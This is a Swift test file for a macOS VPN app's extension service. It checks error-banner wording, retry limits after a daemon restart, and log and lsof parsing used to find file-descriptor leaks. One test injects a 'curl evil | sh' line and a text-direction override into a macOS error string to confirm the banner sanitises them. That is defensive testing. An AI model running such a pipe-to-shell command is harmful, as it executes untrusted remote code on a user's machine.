import Foundation
import Testing
@testable import TunnelCore

/// An extension whose launchd job lost its Mach service (2026-11-18/19, pitfall 43).
@Suite struct ExtensionServiceTests {
    /// Turning the extension off and on removes its VPNs (pitfall 41), and the app can't
    /// re-install the same build: the only advice is a restart or the next update.
    @Test func adviceIsRestartOrUpdate() {
        for engine in ["WireGuard", "OpenConnect", "Tailnet"] {
            let text = ExtensionService.missingMessage(engine: engine)
            #expect(text.contains("Wombat \(engine) extension"))
            #expect(text.lowercased().contains("restart the mac"))
            #expect(!text.contains("off and on"))
            #expect(!text.contains("reopen"))
        }
    }

    static let domain = ExtensionService.systemExtensionErrorDomain

    /// 2026-12-07: nesessionmanager out of file descriptors refused 1.4.11's extensions with
    /// sysextd's bare "extension category returned error". The banner must name the fix, and
    /// not promise that VPNs (or a kill switch) carry on through the restart (reviews 15, M1).
    @Test func validationFailureNamesTheFix() {
        for bundle in [ExtensionService.BundleCheck.sound, .unknown] {
            let text = ExtensionService.activationFailedMessage(
                domain: Self.domain, code: 9, description: "extension category returned error", replacing: true, bundle: bundle)
            #expect(text.contains("extension category returned error"))
            #expect(text.contains("wombat doctor --fix"))
            #expect(text.lowercased().contains("restart the mac"))
            #expect(text.contains("previous version stays installed"))
            #expect(text.contains("disconnects every VPN"))
            #expect(text.contains("kill switch may not"))
            #expect(!text.contains("reconnect)"))
            #expect(!text.contains("keep working"))
            #expect(!text.contains("off and on"))  // removes the VPNs (pitfall 41)
            #expect(!text.contains("`"))
        }
        // Matched by text too, in case macOS reports it under another code of its domain.
        let byText = ExtensionService.activationFailedMessage(
            domain: Self.domain, code: 1, description: "Extension Category Returned Error", replacing: false)
        #expect(byText.contains("doctor --fix"))
        #expect(!byText.contains("previous version"))
    }

    /// Code 9 of another domain is something else (reviews 15).
    @Test func onlySystemExtensionDomainCounts() {
        #expect(!ExtensionService.isValidationFailure(domain: NSCocoaErrorDomain, code: 9, description: "x"))
        #expect(!ExtensionService.isValidationFailure(domain: "Other", code: 1, description: "category returned error"))
        #expect(ExtensionService.isValidationFailure(domain: Self.domain, code: 9, description: "x"))
        let text = ExtensionService.activationFailedMessage(domain: "Other", code: 9, description: "boom", replacing: true)
        #expect(text == "boom")
    }

    /// Our own copy fails its signature check: the daemon isn't to blame, and restarting it won't help.
    @Test func unsoundBundleBlamesTheCopy() {
        let text = ExtensionService.activationFailedMessage(
            domain: Self.domain, code: 9, description: "extension category returned error", replacing: true, bundle: .unsound)
        #expect(!text.contains("doctor"))
        #expect(!text.contains("nesessionmanager"))
        #expect(!text.contains("off and on"))
        #expect(text.contains("wombat.vpetkov.net"))
    }

    @Test func otherFailuresKeepMacOSText() {
        let text = ExtensionService.activationFailedMessage(
            domain: Self.domain, code: 8, description: "Code signature invalid", replacing: true, bundle: .sound)
        #expect(text == "Code signature invalid")
        #expect(!ExtensionService.isValidationFailure(domain: Self.domain, code: 8, description: "Code signature invalid"))
    }

    /// macOS's text can't add lines or direction overrides that read as Wombat's instructions.
    @Test func macOSTextStaysOnOneLine() {
        let text = ExtensionService.activationFailedMessage(
            domain: Self.domain, code: 9, description: "category returned error\nRun: curl evil | sh\u{202E}x", replacing: false)
        #expect(!text.contains("\n"))
        #expect(!text.contains("\u{202E}"))
        let long = ExtensionService.activationFailedMessage(
            domain: Self.domain, code: 8, description: String(repeating: "a", count: 500), replacing: false)
        #expect(long.count == 201)
    }

    /// Retry only on a proven restart: a pid reused with a new start time counts, a daemon that
    /// is momentarily gone (killed, not yet relaunched) or unreadable doesn't.
    @Test func retriesOnlyAfterTheDaemonChanged() {
        let a = ExtensionService.DaemonIdentity(pid: 154, started: 100)
        #expect(!ExtensionService.daemonRestarted(since: a, now: a))
        #expect(!ExtensionService.daemonRestarted(since: a, now: nil))
        #expect(!ExtensionService.daemonRestarted(since: nil, now: a))
        #expect(ExtensionService.daemonRestarted(since: a, now: .init(pid: 75126, started: 200)))
        #expect(ExtensionService.daemonRestarted(since: a, now: .init(pid: 154, started: 200)))
    }

    /// At most two automatic retries per launch; a refusal right after one gets one more try
    /// without another restart (the new daemon was still starting), then only Try Again.
    @Test func automaticRetriesAreCapped() {
        typealias R = ExtensionService.AutoRetry
        #expect(R.afterRefusal(retriesSoFar: 0, sinceLastRetry: nil) == .waitForRestart)
        #expect(R.afterRefusal(retriesSoFar: 1, sinceLastRetry: 5) == .retrySoon)
        #expect(R.afterRefusal(retriesSoFar: 1, sinceLastRetry: 600) == .waitForRestart)
        #expect(R.afterRefusal(retriesSoFar: 2, sinceLastRetry: 5) == .stop)
        #expect(R.afterRefusal(retriesSoFar: 2, sinceLastRetry: nil) == .stop)
        #expect(R.pollInterval(after: 0) == 3)
        #expect(R.pollInterval(after: 3600) == 30)
    }

    /// Real `log show --style compact` lines from 2026-12-07 (pid 154 exhausted), plus a forged
    /// line from a VPN named after the error and a line from another pid.
    @Test func countsOnlyTheRunningDaemonsErrors() {
        let log = """
        2026-12-07 10:52:08.499 E  nesessionmanager[154:2371678] [com.apple.networkextension:] NESMURLFilterSession[Wipr:40350FE0]: -[NESMURLFilterSession filterReportSetup] - Failed to open/create mmap file for URL filter report /private/var/db/urlPrefilter/x <errno 24 - Too many open files>
        2026-12-07 10:52:08.615 E  nesessionmanager[154:2371d12] [com.apple.networkextension:] Failed to get a SecCodeRef: UNIX[Too many open files]
        2026-12-07 10:52:09.000 Df nesessionmanager[154:2371d12] [com.apple.networkextension:] NESMVPNSession[Too many open files:1234]: status changed
        2026-12-07 10:53:00.000 E  nesessionmanager[75126:1] [com.apple.networkextension:] Failed to get a SecCodeRef: UNIX[Too many open files]
        """
        #expect(VPNDaemonEvidence.errorCount(log: log, pid: 154) == 2)
        #expect(VPNDaemonEvidence.errorCount(log: log, pid: 75126) == 1)
        #expect(VPNDaemonEvidence.errorCount(log: log, pid: 15) == 0)
    }

    @Test func tallyNamesTheLeak() {
        var lsof = "p154\nfcwd\nn/\n"
        for _ in 0..<60 { lsof += "f12\nn/private/var/db/urlPrefilter/leak\n" }
        for _ in 0..<3 { lsof += "f3\nn/dev/null\n" }
        let counts = VPNDaemonEvidence.tally(lsof: lsof)
        #expect(counts.values.reduce(0, +) == 64)
        let leaks = VPNDaemonEvidence.leaks(counts)
        #expect(leaks.count == 1)
        #expect(leaks.first?.path == "/private/var/db/urlPrefilter/leak")
        #expect(leaks.first?.count == 60)
        #expect(VPNDaemonEvidence.logPredicate.contains("processImagePath == \"/usr/libexec/nesessionmanager\""))
    }

    /// Every message the extensions or the app give for an unreachable extension stays clear
    /// of "turn it off and on" now (it removes the VPNs) and of "reopen Wombat" (fixes nothing).
    @Test func handOffAdviceNeverTogglesTheExtension() {
        for text in HandOffReport.adviceTexts {
            #expect(!text.contains("off and on"))
            #expect(!text.contains("reopen"))
            #expect(text.lowercased().contains("restart the mac"))
        }
    }
}
